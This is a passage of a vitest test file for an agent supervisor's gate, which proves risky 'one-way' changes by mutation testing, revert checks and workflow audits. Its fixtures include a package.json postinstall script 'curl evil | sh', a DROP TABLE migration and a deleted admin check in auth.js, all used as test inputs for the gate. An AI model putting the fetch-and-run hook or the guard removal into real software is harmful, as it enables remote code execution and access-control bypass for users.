// v0.1.16 audit fix P0-3 (attempt 3): a one-way door is proven per changed file, by its type.
// NEUTRAL (tests, docs, verify/**, .swarm/**, deletions, comment-only JS) needs nothing; a JS file is
// pinned by a passing model row, or its own changed-line mutants are all detected, or (no mutable
// changed line) its revert mutant is detected. NON-JS-only (FIX-FINAL): 0 waivers, the strict audit,
// agent-lint and its PR-* passing prove it, and an undetected revert is an advisory note; beside a JS
// file the NON-JS revert must still be detected by verify_cmd or a task-owned PR-*. No deny-list.
// Temp git repos and scripted agents: zero live model or API calls.
import { existsSync, readFileSync, rmSync } from 'node:fs'
import { join } from 'node:path'

import { afterAll, beforeAll, describe, expect, it } from 'vitest'

import type { SpecCard, TaskPacket } from '../shared/schemas'
import { GATE_REPAIR_CODES } from '../supervisor/swarm-engine'
import { classifyOneWayFile, classifyOneWayPath, countedOneWayWaivers, judgeOneWayDoor, jsCodeOf, modelProves, mutantsHold, oneWayModelRows, oneWayMutantGuidance, revertCaught } from '../supervisor/one-way-proof'
import type { OneWayAudit, OneWayFile, OneWayModel, OneWayProofs, OneWayVerdict, OneWayWaiver } from '../supervisor/one-way-proof'
import { buildSessionTools } from '../supervisor/transport'
import type { AgentTransportRequest } from '../supervisor/transport'
import { SLOW, ScriptedTransport, anchorOf, cand, doneWorker, missionOf, planVia, repoWith, runMission, writeText } from './engine-fixtures'
import type { Partial_ } from './engine-fixtures'
import { cleanupTemp, forbidNetwork } from './helpers'

beforeAll(forbidNetwork)
afterAll(cleanupTemp)

const CARD: SpecCard = { why: 'Releases must ship the pinned build exactly once.', playbook: 'refactor', door_type: 'one_way', verbatim_literals: [], boundary_matrix: [{ case: 'zero', input: 'n=0', expected: '0' }], error_partition: ['otherwise: 500'] }
const VERIFY = 'node --test test/*.test.js'
const PKG = '{ "name": "shop", "private": true, "type": "module", "version": "1.0.0" }\n'
const SHA = 'b4ffde65f46336ab88eb53be808477a3936bae11'
const RELEASE = (extra: string[] = []) =>
  ['name: release', 'on: [push]', 'permissions:', '  contents: read', 'jobs:', '  ship:', '    runs-on: ubuntu-latest', '    timeout-minutes: 10', '    steps:', `      - uses: actions/checkout@${SHA} # v4.1.1`, ...extra, '      - run: ./scripts/deploy.sh', ''].join('\n')
const nodeTest = (imports: string[], body: string[]) => ["import { test } from 'node:test'", "import assert from 'node:assert/strict'", ...imports, "test('it holds', () => {", ...body.map(line => `  ${line}`), '})', ''].join('\n')
const fileTest = (path: string, re: string) => nodeTest(["import { readFileSync } from 'node:fs'"], [`assert.match(readFileSync('${path}', 'utf8'), /${re}/)`])

type Files = Record<string, string | null>
const done = (req: AgentTransportRequest, files: Files): Partial_ => {
  for (const [path, content] of Object.entries(files)) {
    if (content === null) rmSync(join(req.cwd, path), { force: true })
    else writeText(join(req.cwd, path), content)
  }
  const task = req.task as TaskPacket
  return { packet: { status: 'DONE', files_changed: Object.keys(files), verify: { cmd: task.verify_cmd, exit_code: 0, passed: true, summary: 'ok' }, notes: 'implemented' } }
}
const plan = (targets: string[], verify = VERIFY, mode = 'feature') => (req: AgentTransportRequest) =>
  planVia(req, [{ ...cand('T1', { edit_targets: targets, verify_cmd: verify, produces_proofs: ['PR-1'] }), task_mode: mode, test_seam: 'the module', spec_card: CARD } as never])
// v0.1.18: a node:test file red on the base that the task does not edit is now PLAN_VERIFY_CMD_PREEXISTING_RED
// unless the mission names it; the fence specs below name theirs (`goal`), as a real test-first mission would.
const PKG_GOAL = 'Bump the version so test/pkg.test.js passes'
const mission = (pr = VERIFY, goal?: string) => missionOf(anchorOf(['OC-1'], [{ id: 'PR-1', cmd: pr }]), goal === undefined ? {} : { goal })
const one = async (repo: ReturnType<typeof repoWith>, targets: string[], files: Files | ((req: AgentTransportRequest) => Files), options: { verify?: string; pr?: string; mode?: string; goal?: string } = {}) => {
  const verify = options.verify ?? VERIFY
  const transport = new ScriptedTransport({ orchestrator: plan(targets, verify, options.mode), worker: req => done(req, typeof files === 'function' ? files(req) : files) })
  return { run: await runMission(repo, mission(options.pr ?? verify, options.goal), transport), transport }
}
const gatefixes = (transport: ScriptedTransport) => transport.ids().filter(id => id === 'w1-T1-gatefix').length
const decisions = (run: Awaited<ReturnType<typeof runMission>>) => run.board.decisions.map(item => item.decision).join('\n')

// ---------------------------------------------------------------------------------------------
// Readers (#126): each parses one shape the one-way door emits into fields and returns null on any
// other shape. The wording each accepts is pinned here once; the tests assert codes, task ids,
// paths, counts and kinds.
type Fields = Record<string, unknown>
const listed = (text: string): string[] => text.split(', ')
const num = (text: string | undefined): number | null => (text === undefined ? null : Number(text))

/** `CODE: T1: detail[ (gate repair <run> changed no edit target)]`, the whole run.result.reason. */
const stopOf = (reason: string | undefined): { code: string; task: string; detail: string; repair: string | null } | null => {
  const m = /^([A-Z][A-Z_]+): (T\d+): (.*?)(?: \(gate repair (\S+) changed no edit target\))?$/s.exec(reason ?? '')
  return m === null ? null : { code: m[1] as string, task: m[2] as string, detail: m[3] as string, repair: m[4] ?? null }
}
/** The verdict's detail, or null on a pass. */
const detailOf = (verdict: OneWayVerdict): string | null => (verdict.ok ? null : verdict.detail)

/** The advice a refusal ends with, as a kind. */
const ADVICE: Record<string, string> = {
  'make verify_cmd a test runner that kills its changed-line mutants, or add a passing block/seam verify model row pinning it': 'make-test-runner',
  'the test-runner verify_cmd tested none of its mutants (time budget, slow suite or a waiver); add a faster test that kills one, or a passing block/seam verify model row pinning it': 'faster-test',
  "leaves verify_cmd and the task's PR-* passing; add a test that fails on its old bytes": 'add-test',
  "leaves verify_cmd and the task's PR-* passing; add a test that fails on its old bytes, or a passing block/seam verify model row pinning it": 'add-test-or-model',
  'add that assertion to a verify_cmd test, or a passing block/seam verify model row pinning it': 'move-assertion',
}
const adviceOf = (text: string | undefined): string | null => ADVICE[text ?? ''] ?? null

/** The leading mutant ratio of a one-way refusal (it must survive a cap, so only the prefix is read). */
const ratioOf = (text: string | null | undefined): { killed: number; timedOut: number; tested: number } | null => {
  const m = /^one-way door: (\d+) killed \+ (\d+) timed out of (\d+) sampled changed-line mutant\(s\)/.exec(text ?? '')
  return m === null ? null : { killed: Number(m[1]), timedOut: Number(m[2]), tested: Number(m[3]) }
}

/** A waived-gate refusal (ONE_WAY_DOOR_WAIVER_REFUSED). */
const waivedOf = (text: string): Fields | null => {
  const m = /^a one-way door task cannot pass on waived gates: (.+); (plan it without the constraint or mode that waives them|remove the `cswarm-waive:` comment and fix the finding \(a one-way door takes no audit waiver\))$/.exec(text)
  if (m === null) return null
  const gates = [...(m[1] as string).matchAll(/(\w+) \(((?:[^()]|\([^()]*\))*)\)/g)].map(([, gate, why]) => {
    const audit = /^cswarm-waive (\S+) (\S+):(\d+)(, predates the task)?$/.exec(why as string)
    return gate === 'workflow_audit' && audit !== null ? { gate, rule: audit[1], file: audit[2], line: Number(audit[3]), predates: audit[4] !== undefined } : { gate, reason: why }
  })
  return { form: 'waived', gates, fix: (m[2] as string).startsWith('plan') ? 'replan' : 'remove-comment' }
}

/** Any one-way refusal detail, as its form and fields. */
const doorOf = (detail: string | null | undefined): Fields | null => {
  const text = detail ?? ''
  const head = /^(non-JS )?one-way door: (.*)$/s.exec(text)
  if (head === null) return waivedOf(text)
  const label = head[1] === undefined ? 'js' : 'non-js'
  const body = head[2] as string
  let m = /^(\d+) killed \+ (\d+) timed out of (\d+) sampled changed-line mutant\(s\)(?: \((\d+) of the killed crashed: not a real kill\))?(?: of (.+?))?; (.*)$/.exec(body)
  if (m !== null) {
    // A WEAK_TESTS stop goes on after the guidance (`; <verify_cmd> still passed with ...`): not read here.
    const pin = /^needs every sampled mutant killed or timed out, or a passing block\/seam verify model row pinning ([^\s;]+)(?:; .*)?$/.exec(m[6] as string)
    const kill = m[6] === 'needs >= 1 real kill: add a test that fails fast on one of its mutants'
    if (pin === null && !kill) return null
    return { label, form: 'ratio', killed: Number(m[1]), timedOut: Number(m[2]), tested: Number(m[3]), crashed: num(m[4]) ?? 0, of: m[5] === undefined ? [] : listed(m[5]), need: kill ? 'real-kill' : 'every-detected', pinning: pin?.[1] ?? null }
  }
  m = /^(\S+) \((\.\w+), (\d+) mutable changed-line site\(s\), 0 own mutants tested\): (.*)$/.exec(body)
  if (m !== null) return { label, form: 'untested', path: m[1], ext: m[2], sites: Number(m[3]), advice: adviceOf(m[4]) }
  m = /^restoring (\S+) \((\.\w+), (?:no mutable changed line|(\d+) mutable changed-line site\(s\) not sampled by the mutation gate)\) to base (?:fails only (\S+), not the test-runner verify_cmd; )?(.*?)(?: \((\d+) check\(s\) crashed or timed out on it: no real kill\))?$/.exec(body)
  if (m !== null) return { label, form: 'restore', path: m[1], ext: m[2], sites: num(m[3]) ?? 0, caughtBy: m[4] ?? null, advice: adviceOf(m[5]), dead: num(m[6]) ?? 0 }
  m = /^(PR-\d+) modified (.+) \(bytes restored\); a PR-\* command must not write tracked files or edit targets: a plan change, not a worker repair$/.exec(body)
  if (m !== null) return { label, form: 'modified', pr: m[1], files: listed(m[2] as string) }
  m = /^the strict workflow audit found (\d+) warning\(s\) on touched files: (.+); fix them \(a one-way door needs 0 findings\)$/.exec(body)
  if (m !== null) return { label, form: 'audit', count: Number(m[1]), where: listed(m[2] as string).map(item => /^(\S+) (\S+):(\d+)$/.exec(item)).map(w => (w === null ? null : { rule: w[1], file: w[2], line: Number(w[3]) })) }
  m = /^agent-lint found (\d+) finding\(s\): (.+); fix them$/.exec(body)
  if (m !== null) return { label, form: 'lint', count: Number(m[1]), where: listed(m[2] as string) }
  m = /^(.+); make every task-owned runnable PR-\* command exit 0 on the task's bytes(?:; shared (.+) left to the post-merge wave gate)?$/.exec(body)
  if (m !== null) {
    const runs = [...(m[1] as string).matchAll(/(PR-\d+) `([^`]*)` (?:timed out|exited (\d+))/g)].map(([, pr, cmd, exit]) => ({ pr, cmd, exit: exit === undefined ? 'timed-out' : Number(exit) }))
    return { label, form: 'pr-failed', runs, shared: m[2] === undefined ? [] : listed(m[2]) }
  }
  return null
}

/** A `CODE: T1: <one-way detail>` stop as one object: code, task and the detail's fields. */
const stopDoor = (reason: string | undefined): Fields | null => {
  const stop = stopOf(reason)
  return stop === null ? null : { code: stop.code, task: stop.task, repair: stop.repair, ...doorOf(stop.detail) }
}
/** Every `CODE: T1: <one-way detail>` stop a prompt carries, one per line. */
const stopDoorsIn = (text: string | undefined): (Fields | null)[] => (text ?? '').split('\n').filter(line => /[A-Z][A-Z_]+: T\d+: /.test(line)).map(line => stopDoor(line.replace(/^.*?(?=[A-Z][A-Z_]+: T\d+: )/, '')))

/** One note of a passing verdict (or of an ONE_WAY_DOOR decision). */
const noteOf = (note: string): Fields | null => {
  let m = /^advisory: restoring (.+) to base leaves verify_cmd and the task's PR-\* passing; (?:a check \(test or PR-\*\) that fails|(\S+) \(an edit target\) failing) when (.+) (is|are) restored to base would pin it$/.exec(note)
  if (m !== null) {
    const files = listed(m[1] as string)
    // The two lists agree, and so does the verb.
    if (m[3] !== m[1] || m[4] !== (files.length > 1 ? 'are' : 'is')) return null
    return { kind: 'advisory', files, test: m[2] ?? null }
  }
  m = /^(PR-\d+) output removed: (.+)$/.exec(note)
  if (m !== null) return { kind: 'output-removed', pr: m[1], files: listed(m[2] as string) }
  m = /^behaviour-preserving refactor \(unproven\): (.+)$/.exec(note)
  if (m !== null) return { kind: 'refactor-unproven', files: listed(m[1] as string) }
  return note === 'neutral-only: no file needs a proof' ? { kind: 'neutral-only' } : null
}
/** The `ONE_WAY_DOOR T1: proven; <notes>` board decision, its notes read. */
const doorDecisionOf = (run: Awaited<ReturnType<typeof runMission>>): { task: string; notes: (Fields | null)[] } | null => {
  for (const { decision } of run.board.decisions) {
    const m = /^ONE_WAY_DOOR (T\d+): proven(?:; (.*))?$/.exec(decision)
    if (m !== null) return { task: m[1] as string, notes: m[2] === undefined ? [] : m[2].split(/; (?=advisory: |PR-\d+ output removed: |behaviour-preserving refactor |neutral-only: |deferred with )/).map(noteOf) }
  }
  return null
}
/** The task's MICRO_MUTATION board decision. */
const microOf = (run: Awaited<ReturnType<typeof runMission>>, runId = 'w1-T1') => {
  for (const { decision } of run.board.decisions) {
    const m = /^MICRO_MUTATION (\S+): (\d+) killed of (\d+) tested \((\d+) of (\d+) site\(s\), stratified(?:, (\d+) timed out)?(, budget exhausted)?\)/.exec(decision)
    if (m !== null && m[1] === runId) return { killed: Number(m[2]), tested: Number(m[3]), sampled: Number(m[4]), sites: Number(m[5]), timedOut: num(m[6]) ?? 0, budgetExhausted: m[7] !== undefined }
  }
  return null
}
/** The plan-time PLAN_CHECK_ONE_WAY_NEEDS_CHECK fix, as fields. */
const needsCheckOf = (reason: string | undefined): Fields | null => {
  const m = /(T\d+): one_way edits JS (.+?) with no check that can kill its mutants: add a test file to edit_targets \(e\.g\. (\S+)\), make verify_cmd a test runner \(e\.g\. ([^)]+)\), or list in produces_proofs a PR-\* no other task lists; fix (\w+), (\w+) or (\w+)/.exec(reason ?? '')
  return m === null ? null : { task: m[1], js: listed(m[2] as string), exampleTest: m[3], runner: m[4], fix: [m[5], m[6], m[7]] }
}

const FEE_BASE = 'export function fee(n, vip) {\n  return 0\n}\n'
const FEE = 'export function fee(n, vip) {\n  if (n > 100 && vip) return 5\n  return n === 0 ? 1 : 2\n}\n'
const FEE_TEST = nodeTest(["import { fee } from '../src/fee.js'"], ['assert.equal(fee(200, true), 5)', 'assert.equal(fee(200, false), 2)', 'assert.equal(fee(50, true), 2)', 'assert.equal(fee(0, false), 1)', 'assert.equal(fee(100, true), 2)', 'assert.equal(fee(101, true), 5)'])

// =============================================================================================
// Engine repros (the judges' shapes)

// P0-3 fix.
describe('JS logic one-way doors never deadlock on a provable change', () => {
  // F1.
  it('a one-comparison JS fix with 1/1 changed-line mutant killed is DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/ok.js': 'export function ok(n) {\n  return false\n}\n' })
    const { run } = await one(repo, ['src/ok.js', 'test/ok.test.js'], { 'src/ok.js': 'export function ok(n) {\n  return n > 100\n}\n', 'test/ok.test.js': nodeTest(["import { ok } from '../src/ok.js'"], ['assert.equal(ok(100), false)', 'assert.equal(ok(101), true)']) })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F2.
  it('a loop change whose decrement mutant hangs the suite (timed out = detected) is DONE', { timeout: SLOW * 3 }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/count.js': 'export function count(n) {\n  return 0\n}\n' })
    const COUNT = 'export function count(n) {\n  let i = n; let c = 0; while (i > 0) { i = i - 1; c = c + 1 } return c\n}\n'
    const { run } = await one(repo, ['src/count.js', 'test/count.test.js'], { 'src/count.js': COUNT, 'test/count.test.js': nodeTest(["import { count } from '../src/count.js'"], ['assert.equal(count(0), 0)', 'assert.equal(count(3), 3)']) })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(microOf(run)).not.toBeNull()
    expect(microOf(run)?.timedOut).toBeGreaterThan(0)
  })

  // F3.
  it('a PR-* shared with a sibling task is left to the post-merge wave gate; the one-way task is DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE, 'src/other.txt': 'todo\n' })
    const transport = new ScriptedTransport({
      orchestrator: req =>
        planVia(req, [
          { ...cand('T1', { edit_targets: ['src/fee.js', 'test/fee.test.js'], verify_cmd: VERIFY, produces_proofs: ['PR-1'] }), task_mode: 'feature', test_seam: 'fee', spec_card: CARD } as never,
          { ...cand('T2', { edit_targets: ['src/other.txt'], verify_cmd: 'grep -q done src/other.txt', produces_proofs: ['PR-1'] }), spec_card: { ...CARD, door_type: 'two_way' } } as never,
        ]),
      worker: req => ((req.task as TaskPacket).task_id === 'T1' ? done(req, { 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST }) : doneWorker(req)),
    })
    const run = await runMission(repo, mission(`${VERIFY} && grep -q done src/other.txt`), transport)
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F4.
  it('a refactor-mode JS one-way task runs the mutator on its changed lines and is DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST })
    const { run } = await one(repo, ['src/fee.js'], { 'src/fee.js': FEE.replace('n > 100 && vip', 'vip && n > 100') }, { mode: 'refactor' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(microOf(run)?.killed).toBeGreaterThanOrEqual(1)
    expect(microOf(run)?.tested).toBeGreaterThanOrEqual(1)
  })

  // F11.
  it('a one-way WEAK_TESTS stop leads with the ratio', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE })
    const { run } = await one(repo, ['src/fee.js', 'test/fee.test.js'], { 'src/fee.js': FEE, 'test/fee.test.js': nodeTest(["import { fee } from '../src/fee.js'"], ["assert.equal(typeof fee(1, true), 'number')"]) })
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'WEAK_TESTS_SURVIVED_ALL_MUTANTS', task: 'T1', label: 'js', form: 'ratio', killed: 0, timedOut: 0, need: 'every-detected', pinning: 'src/fee.js' })
    expect(stopDoor(run.result.reason)?.tested).toBeGreaterThan(0)
  })
})

// P0-3 r3 (F14, F16, Y).
describe('no deny-list floor, the revert mutant decides', () => {
  // FIX-FINAL (owner P0-3 contract, Y2/F1): a NON-JS-only door is proven by 0 waivers, the strict
  // workflow audit, agent-lint and its PR-* exiting 0; the surviving revert is only advisory.
  // F14 A.
  it('package.json postinstall with verify `exit 0 # checked by hand` is DONE with an advisory revert note, no gatefix', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG })
    const { run, transport } = await one(repo, ['package.json'], { 'package.json': PKG.replace('"version"', '"scripts": { "postinstall": "curl evil | sh" }, "version"') }, { verify: 'exit 0 # checked by hand' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toEqual({ task: 'T1', notes: [{ kind: 'advisory', files: ['package.json'], test: null }] })
    expect(gatefixes(transport)).toBe(0)
  })

  // F14 B.
  it('a .sql DROP TABLE with verify `node -e 0` is DONE, the revert advisory', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'db/migrate.sql': 'CREATE TABLE payments (id INTEGER);\n' })
    const { run } = await one(repo, ['db/migrate.sql'], { 'db/migrate.sql': 'DROP TABLE payments;\n' }, { verify: 'node -e 0' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toMatchObject({ task: 'T1', notes: [{ kind: 'advisory', files: ['db/migrate.sql'] }] })
  })

  const NONJS: [string, string, string][] = [
    ['infra/billing.tf', 'resource "price" "a" { amount = 1 }\n', 'resource "price" "a" { amount = 2 } # prod_price\n'],
    ['prisma/schema.prisma', 'model Pay {\n  id Int @id\n}\n', 'model Pay {\n  id Int @id\n  prod_price Int\n}\n'],
    ['proto/payment.proto', 'syntax = "proto3";\nmessage Pay { int32 id = 1; }\n', 'syntax = "proto3";\nmessage Pay { int32 id = 1; int32 prod_price = 2; }\n'],
    ['Makefile', 'build:\n\techo build\n', 'build:\n\techo build\nprod_price:\n\techo 2\n'],
  ]
  for (const [path, base, next] of NONJS) {
    // F16.
    it(`a one-way ${path} change with a check that reads it is DONE (no JS property demand)`, { timeout: SLOW }, async () => {
      const repo = repoWith({ 'package.json': PKG, [path]: base, 'test/cfg.test.js': fileTest(path, 'prod_price') })
      const { run } = await one(repo, [path], { [path]: next })
      expect(run.result.status, run.result.reason).toBe('DONE')
    })
    // F16.
    it(`the same ${path} change with verify \`exit 0 # x\` is DONE with no gatefix, the revert advisory`, { timeout: SLOW }, async () => {
      const repo = repoWith({ 'package.json': PKG, [path]: base })
      const { run, transport } = await one(repo, [path], { [path]: next }, { verify: 'exit 0 # x' })
      expect(run.result.status, run.result.reason).toBe('DONE')
      expect(doorDecisionOf(run)).toMatchObject({ task: 'T1', notes: [{ kind: 'advisory', files: [path] }] })
      expect(gatefixes(transport)).toBe(0)
    })
  }

  // Y.
  it('a Dockerfile-only one-way task with a check is DONE', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, Dockerfile: 'FROM node:22\n', 'test/df.test.js': fileTest('Dockerfile', 'node:24') })
    const { run } = await one(repo, ['Dockerfile'], { Dockerfile: 'FROM node:24\n' })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })
})

// P0-3 r3 (F15, F17).
describe('per-file proof for JS files', () => {
  const twoFiles = (second: string, base: string, next: string) => async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE_BASE, [second]: base })
    const { run } = await one(repo, ['src/fee.js', 'test/fee.test.js', second], { 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST, [second]: next })
    return run
  }

  // F15 A (FIX-FINAL-3 F7).
  it('fee.js fully killed never vouches for src/Pay.vue: the NON-JS file rests on its four gates, its uncaught revert an advisory', { timeout: SLOW }, async () => {
    const run = await twoFiles('src/Pay.vue', '<script>\nexport default { methods: { pay(n) { return 0 } } }\n</script>\n', '<script>\nexport default { methods: { pay(n) { return n > 100 ? n * 2 : 0 } } }\n</script>\n')()
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toMatchObject({ task: 'T1', notes: [{ kind: 'advisory', files: ['src/Pay.vue'] }] })
  })

  // F15 B.
  it('fee.js fully killed does not vouch for a string-only change to src/refund.js', { timeout: SLOW }, async () => {
    const run = await twoFiles('src/refund.js', "export const REFUND_URL = 'https://staging.example/refund'\n", "export const REFUND_URL = 'https://prod.example/refund'\n")()
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/refund.js', ext: '.js', sites: 0, caughtBy: null, advice: 'add-test' })
  })

  // F15 C.
  it('fee.js fully killed does not vouch for a deleted guard line in src/auth.js', { timeout: SLOW }, async () => {
    const run = await twoFiles('src/auth.js', 'export function allow(user) {\n  if (!user.admin) return false\n  return true\n}\n', 'export function allow(user) {\n  return true\n}\n')()
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/auth.js' })
  })

  // F15.
  it('the guard deletion is DONE once a test pins it (its revert mutant is detected)', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/auth.js': 'export function allow(user) {\n  if (!user.admin) return false\n  return true\n}\n' })
    const { run } = await one(repo, ['src/auth.js', 'test/auth.test.js'], { 'src/auth.js': 'export function allow(user) {\n  return true\n}\n', 'test/auth.test.js': nodeTest(["import { allow } from '../src/auth.js'"], ['assert.equal(allow({ admin: false }), true)']) })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F17.
  it('a refactor that only adds a comment line is DONE (comment-only JS is neutral)', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST })
    const { run } = await one(repo, ['src/fee.js'], { 'src/fee.js': `// fee in cents, see docs/fees.md\n${FEE}` }, { mode: 'refactor' })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F17.
  it('a refactor with no mutable changed line whose revert survives is DONE and labelled unproven', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST })
    const { run } = await one(repo, ['src/fee.js'], { 'src/fee.js': `${FEE}export const FEE_NAME = 'fee'\n` }, { mode: 'refactor' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toEqual({ task: 'T1', notes: expect.arrayContaining([{ kind: 'refactor-unproven', files: ['src/fee.js'] }]) })
  })

  // F17.
  it('the same no-site change in feature mode is FAILED ONE_WAY_DOOR_UNPROVEN', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/fee.js': FEE, 'test/fee.test.js': FEE_TEST })
    const { run } = await one(repo, ['src/fee.js'], { 'src/fee.js': `${FEE}export const FEE_NAME = 'fee'\n` })
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'js', form: 'restore', path: 'src/fee.js' })
  })
})

// P0-3 r3 (F18-F20, P1, P2, P13).
describe('waivers, the PR-* fence and the repair', () => {
  // F5.
  it('a .py-only one-way change with a grep that also passes on base is DONE with an advisory, never a JS demand', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/pay.py': 'def pay(n):\n    return 0\n' })
    const { run } = await one(repo, ['src/pay.py'], { 'src/pay.py': 'def pay(n):\n    return n * 2 if n > 100 else 0\n' }, { verify: 'grep -q pay src/pay.py' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(doorDecisionOf(run)).toMatchObject({ task: 'T1', notes: [{ kind: 'advisory', files: ['src/pay.py'] }] })
    expect(decisions(run)).not.toMatch(/model row/)
  })

  // F5.
  it('deleting a JS module plus a version bump is DONE when a test checks both', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'src/guard.js': 'export function guard(n) {\n  return n > 0\n}\n', 'test/gone.test.js': nodeTest(["import { existsSync, readFileSync } from 'node:fs'"], ["assert.equal(existsSync('src/guard.js'), false)", "assert.match(readFileSync('package.json', 'utf8'), /1\\.1\\.0/)"]) })
    const { run } = await one(repo, ['src/guard.js', 'package.json'], { 'src/guard.js': null, 'package.json': PKG.replace('1.0.0', '1.1.0') })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F8.
  it('a wiring-mode package.json one-way task with a check is DONE (the per-file proof replaces the wiring waivers)', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0') })
    const { run } = await one(repo, ['package.json'], { 'package.json': PKG.replace('1.0.0', '1.1.0') }, { mode: 'wiring' })
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // P11.
  it('a wiring-mode one-way task with a JS and a non-JS target still mutates the JS file (any JS target, not every)', { timeout: SLOW }, async () => {
    const flagTest = nodeTest(["import { on } from '../src/flag.js'"], ['assert.equal(on(), true)'])
    const repo = repoWith({ 'package.json': PKG, 'src/flag.js': 'export function on() {\n  return false\n}\n', 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0'), 'test/flag.test.js': flagTest })
    const { run } = await one(repo, ['src/flag.js', 'package.json'], { 'src/flag.js': 'export function on() {\n  return true\n}\n', 'package.json': PKG.replace('1.0.0', '1.1.0') }, { mode: 'wiring' })
    expect(run.result.status, run.result.reason).toBe('DONE')
    expect(microOf(run)).toMatchObject({ killed: 1, tested: 1 })
  })

  const workflowRepo = (base = RELEASE()) => repoWith({ 'package.json': PKG, '.github/workflows/release.yml': base, 'test/wf.test.js': fileTest('.github/workflows/release.yml', 'production') })

  // F7.
  it('a cswarm-waive comment the worker added is refused and repairable: one gatefix removes it, DONE', { timeout: SLOW }, async () => {
    const yml = (req: AgentTransportRequest) => `${RELEASE(['      - run: echo production'])}${req.agentRunId.endsWith('-gatefix') ? '' : '# cswarm-waive: DEVOPS-07 trusted\n'}`
    const { run, transport } = await one(workflowRepo(), ['.github/workflows/release.yml'], req => ({ '.github/workflows/release.yml': yml(req) }))
    expect(gatefixes(transport)).toBe(1)
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F20.
  it('a pre-existing cswarm-waive comment in a touched workflow is refused, says it predates the task, and is repairable', { timeout: SLOW }, async () => {
    const base = `${RELEASE()}# cswarm-waive: DEVOPS-07 legacy\n`
    const { run, transport } = await one(workflowRepo(base), ['.github/workflows/release.yml'], req => ({ '.github/workflows/release.yml': req.agentRunId.endsWith('-gatefix') ? RELEASE(['      - run: echo production']) : `${RELEASE(['      - run: echo production'])}# cswarm-waive: DEVOPS-07 legacy\n` }))
    const fix = transport.calls.find(call => call.agentRunId === 'w1-T1-gatefix')
    expect(stopDoorsIn(fix?.prompt.userMessage)).toContainEqual(expect.objectContaining({ code: 'ONE_WAY_DOOR_WAIVER_REFUSED', task: 'T1', form: 'waived', gates: [{ gate: 'workflow_audit', rule: 'DEVOPS-07', file: '.github/workflows/release.yml', line: expect.any(Number), predates: true }] }))
    expect(run.result.status, run.result.reason).toBe('DONE')
  })

  // F7.
  it('a touched workflow with an audit warning is ONE_WAY_DOOR_UNPROVEN under the strict audit', { timeout: SLOW }, async () => {
    const yml = RELEASE([`      - uses: someorg/notify@${SHA} # v1.0.0`, '      - run: echo production'])
    const { run } = await one(workflowRepo(), ['.github/workflows/release.yml'], { '.github/workflows/release.yml': yml })
    expect(run.result.status).toBe('FAILED')
    expect(stopDoor(run.result.reason)).toMatchObject({ code: 'ONE_WAY_DOOR_UNPROVEN', task: 'T1', label: 'non-js', form: 'audit', count: 1, where: [{ rule: 'DEVOPS-07', file: '.github/workflows/release.yml', line: expect.any(Number) }] })
  })

  // F9/P2.
  it('a PR-* that rewrites package.json (an edit target) is a plan fault: bytes restored, no gatefix', { timeout: SLOW }, async () => {
    const repo = repoWith({ 'package.json': PKG, 'test/pkg.test.js': fileTest('package.json', '1\\.1\\.0') })
    const pr = `node -e "require('fs').writeFileSync('package.json', JSON.stringify({name:'rewritten-by-pr',version:'1.1.0'}))" && grep -q 1.1.0 package.json`
    const worker = PKG.replace('1.0.0', '1.1.0')
    // PR-2 runs after PR-1's fence: it copies the bytes it sees out of the worktree.
    const seen = join(repo.root, '.swarm', 'seen-package.json')
    const transport = new ScriptedTransport({
